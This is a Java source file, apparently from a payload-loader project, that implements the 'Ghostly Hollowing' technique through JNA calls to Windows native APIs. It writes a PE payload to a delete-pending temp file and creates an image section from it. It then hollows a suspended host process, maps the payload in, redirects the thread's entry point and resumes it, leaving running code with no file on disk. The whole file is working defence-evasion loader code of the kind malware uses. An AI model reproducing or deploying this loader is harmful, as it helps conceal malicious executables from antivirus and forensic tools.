package dev.jbootstrap.payload.mem;

import java.nio.file.Files;
import java.nio.file.Path;
import java.util.Locale;

import com.sun.jna.Memory;
import com.sun.jna.Pointer;
import com.sun.jna.platform.win32.Kernel32;
import com.sun.jna.platform.win32.WinBase;
import com.sun.jna.platform.win32.WinDef.DWORD;
import com.sun.jna.platform.win32.WinNT;
import com.sun.jna.platform.win32.WinNT.HANDLE;
import com.sun.jna.ptr.IntByReference;
import com.sun.jna.ptr.PointerByReference;

import dev.jbootstrap.payload.api.DevLog;

/**
 * Ghostly Hollowing (hasherezade) — <b>writes a delete-pending temp file</b>
 * for {@code NtCreateSection(SEC_IMAGE)}. Not used by {@link MemoryExec}
 * (diskless mode). Kept for reference / experiments only.
 */
public final class GhostProcessLoader {

    private static final int CREATE_SUSPENDED = 0x00000004;
    private static final int CREATE_NEW_CONSOLE = 0x00000010;
    private static final int DELETE = 0x00010000;
    private static final int GENERIC_READ = 0x80000000;
    private static final int GENERIC_WRITE = 0x40000000;
    private static final int FILE_ATTRIBUTE_TEMPORARY = 0x100;
    private static final int FILE_ATTRIBUTE_NORMAL = 0x80;

    private GhostProcessLoader() {}

    public record Result(boolean ok, Integer pid, String message) {}

    public static Result loadAndRun(byte[] peBytes, String displayName) {
        String label = displayName == null || displayName.isBlank() ? "pe.exe" : displayName;
        if (peBytes == null || peBytes.length == 0) {
            return new Result(false, null, "empty payload");
        }
        String os = System.getProperty("os.name", "").toLowerCase(Locale.ROOT);
        if (!os.contains("windows") || !WinProcessMemory.isHost64()) {
            return new Result(false, null, "Ghostly Hollowing requires 64-bit Windows");
        }

        HANDLE section = null;
        WinBase.PROCESS_INFORMATION pi = null;
        boolean resumed = false;
        try {
            PeImage pe = PeImage.parse(peBytes);
            if (!pe.isAmd64() || !pe.pe32Plus) {
                return new Result(false, null, "only x64 PE32+ supported");
            }
            DevLog.info("fs", "Ghosting parse ok file=" + peBytes.length
                    + " sizeOfImage=" + pe.sizeOfImage
                    + " epRva=0x" + Integer.toHexString(pe.entryPointRva));

            section = createGhostSection(peBytes);
            long sectionVal = Pointer.nativeValue(section.getPointer());
            if (sectionVal == 0 || sectionVal == -1L) {
                return new Result(false, null, "NtCreateSection returned invalid handle");
            }
            DevLog.info("fs", "Ghosting SEC_IMAGE section=0x" + Long.toHexString(sectionVal)
                    + " (backing file deleted)");

            String host = WinProcessMemory.hollowHostPath();
            pi = createSuspendedHost(host, pe.isGui());
            int pid = pi.dwProcessId != null ? pi.dwProcessId.intValue() : 0;
            DevLog.info("fs", "Ghosting host suspended pid=" + pid);

            Memory ctx = WinProcessMemory.getThreadContext(pi.hThread);
            long peb = ctx.getLong(WinProcessMemory.CTX_RDX);
            if (peb == 0) {
                throw new PeLoadException("PEB is 0");
            }
            long hostBase = WinProcessMemory.readRemoteU64(pi.hProcess, peb + NativeGhost.PEB_IMAGE_BASE);
            DevLog.info("fs", "Ghosting peb=0x" + Long.toHexString(peb)
                    + " hostBase=0x" + Long.toHexString(hostBase));

            int unmap = NativeGhost.Ntdll.INSTANCE.NtUnmapViewOfSection(
                    pi.hProcess, Pointer.createConstant(hostBase));
            if (unmap != 0) {
                DevLog.info("fs", "Ghosting NtUnmap " + NativeGhost.ntHex(unmap) + " (continuing)");
            }

            // Let the kernel choose the base (ASLR) — avoids preferred-base conflicts.
            PointerByReference baseRef = new PointerByReference();
            Memory viewSize = new Memory(8);
            viewSize.setLong(0, 0);
            int mapSt = NativeGhost.Ntdll.INSTANCE.NtMapViewOfSection(
                    section,
                    pi.hProcess,
                    baseRef,
                    0L,
                    0L,
                    null,
                    viewSize,
                    NativeGhost.ViewShare,
                    0,
                    NativeGhost.PAGE_READONLY);
            if (!NativeGhost.ntOk(mapSt) && mapSt != NativeGhost.STATUS_IMAGE_NOT_AT_BASE) {
                throw new PeLoadException("NtMapViewOfSection failed " + NativeGhost.ntHex(mapSt));
            }
            Pointer mapped = baseRef.getValue();
            if (mapped == null) {
                throw new PeLoadException("NtMapViewOfSection returned null base");
            }
            long imageBase = Pointer.nativeValue(mapped);
            long entry = imageBase + (pe.entryPointRva & 0xFFFFFFFFL);
            DevLog.info("fs", "Ghosting mapped MEM_IMAGE base=0x" + Long.toHexString(imageBase)
                    + " entry=0x" + Long.toHexString(entry)
                    + " status=" + NativeGhost.ntHex(mapSt));

            WinProcessMemory.writeRemoteU64(pi.hProcess, peb + NativeGhost.PEB_IMAGE_BASE, imageBase);
            ctx.setLong(WinProcessMemory.CTX_RIP, entry);
            WinProcessMemory.setThreadContext(pi.hThread, ctx);
            WinProcessMemory.resume(pi.hThread);
            resumed = true;

            NativeGhost.Ntdll.INSTANCE.NtClose(section);
            section = null;

            boolean alive = WinProcessMemory.stillAlive(pi.hProcess, 700);
            if (!alive) {
                Integer code = WinProcessMemory.exitCode(pi.hProcess);
                return new Result(false, pid, "ghost process died immediately exit="
                        + code + " pid=" + pid + " (" + label + ")");
            }
            return new Result(true, pid, "ghosted in-memory pid=" + pid
                    + " base=0x" + Long.toHexString(imageBase) + " (" + label + ")");
        } catch (PeLoadException e) {
            return new Result(false, null, e.getMessage());
        } catch (Throwable e) {
            return new Result(false, null, "Ghosting failed: " + e.getClass().getSimpleName()
                    + ": " + e.getMessage());
        } finally {
            if (section != null) {
                try {
                    NativeGhost.Ntdll.INSTANCE.NtClose(section);
                } catch (Throwable ignored) {
                    /* ignore */
                }
            }
            if (pi != null) {
                if (!resumed) {
                    WinProcessMemory.kill(pi);
                }
                WinProcessMemory.closeProcessHandles(pi);
            }
        }
    }

    private static WinBase.PROCESS_INFORMATION createSuspendedHost(String hostPath, boolean gui)
            throws PeLoadException {
        WinBase.STARTUPINFO si = new WinBase.STARTUPINFO();
        si.cb = new DWORD(si.size());
        WinBase.PROCESS_INFORMATION pi = new WinBase.PROCESS_INFORMATION();
        int flags = CREATE_SUSPENDED | (gui ? 0 : CREATE_NEW_CONSOLE);
        boolean ok = Kernel32.INSTANCE.CreateProcess(
                hostPath,
                hostPath,
                null,
                null,
                false,
                new DWORD(flags),
                null,
                null,
                si,
                pi);
        if (!ok) {
            throw new PeLoadException("CreateProcess host failed: " + Kernel32.INSTANCE.GetLastError());
        }
        return pi;
    }

    /**
     * CreateFile → delete-pending → WriteFile → NtCreateSection(SEC_IMAGE) → close file
     * (file unlinked; image lives in the section object only).
     */
    private static HANDLE createGhostSection(byte[] peBytes) throws PeLoadException {
        Path temp;
        try {
            temp = Files.createTempFile("gh-", ".tmp");
        } catch (Exception e) {
            throw new PeLoadException("temp create failed: " + e.getMessage());
        }
        String path = temp.toAbsolutePath().toString();

        HANDLE file = Kernel32.INSTANCE.CreateFile(
                path,
                GENERIC_READ | GENERIC_WRITE | DELETE,
                WinNT.FILE_SHARE_READ | WinNT.FILE_SHARE_WRITE,
                null,
                WinNT.CREATE_ALWAYS,
                FILE_ATTRIBUTE_NORMAL | FILE_ATTRIBUTE_TEMPORARY,
                null);
        if (file == null || WinBase.INVALID_HANDLE_VALUE.equals(file)) {
            tryDelete(temp);
            throw new PeLoadException("CreateFile failed: " + Kernel32.INSTANCE.GetLastError());
        }

        NativeGhost.FILE_DISPOSITION_INFORMATION disp = new NativeGhost.FILE_DISPOSITION_INFORMATION();
        disp.DeleteFile = 1;
        disp.write();
        NativeGhost.IO_STATUS_BLOCK iosb = new NativeGhost.IO_STATUS_BLOCK();
        int st = NativeGhost.Ntdll.INSTANCE.NtSetInformationFile(
                file, iosb, disp, disp.size(), NativeGhost.FileDispositionInformation);
        if (!NativeGhost.ntOk(st)) {
            Kernel32.INSTANCE.CloseHandle(file);
            tryDelete(temp);
            throw new PeLoadException("delete-pending failed " + NativeGhost.ntHex(st));
        }

        IntByReference written = new IntByReference();
        if (!Kernel32.INSTANCE.WriteFile(file, peBytes, peBytes.length, written, null)) {
            int err = Kernel32.INSTANCE.GetLastError();
            Kernel32.INSTANCE.CloseHandle(file);
            tryDelete(temp);
            throw new PeLoadException("WriteFile failed err=" + err);
        }

        PointerByReference sectionRef = new PointerByReference();
        st = NativeGhost.Ntdll.INSTANCE.NtCreateSection(
                sectionRef,
                NativeGhost.SECTION_ALL_ACCESS,
                null,
                null,
                NativeGhost.PAGE_READONLY,
                NativeGhost.SEC_IMAGE,
                file);
        // Close file → delete completes; section keeps MEM_IMAGE data.
        Kernel32.INSTANCE.CloseHandle(file);
        tryDelete(temp);

        if (!NativeGhost.ntOk(st)) {
            throw new PeLoadException("NtCreateSection(SEC_IMAGE) failed " + NativeGhost.ntHex(st));
        }
        Pointer sp = sectionRef.getValue();
        if (sp == null) {
            throw new PeLoadException("NtCreateSection returned null section handle");
        }
        return new HANDLE(sp);
    }

    private static void tryDelete(Path p) {
        try {
            Files.deleteIfExists(p);
        } catch (Exception ignored) {
            /* already delete-pending / gone */
        }
    }
}
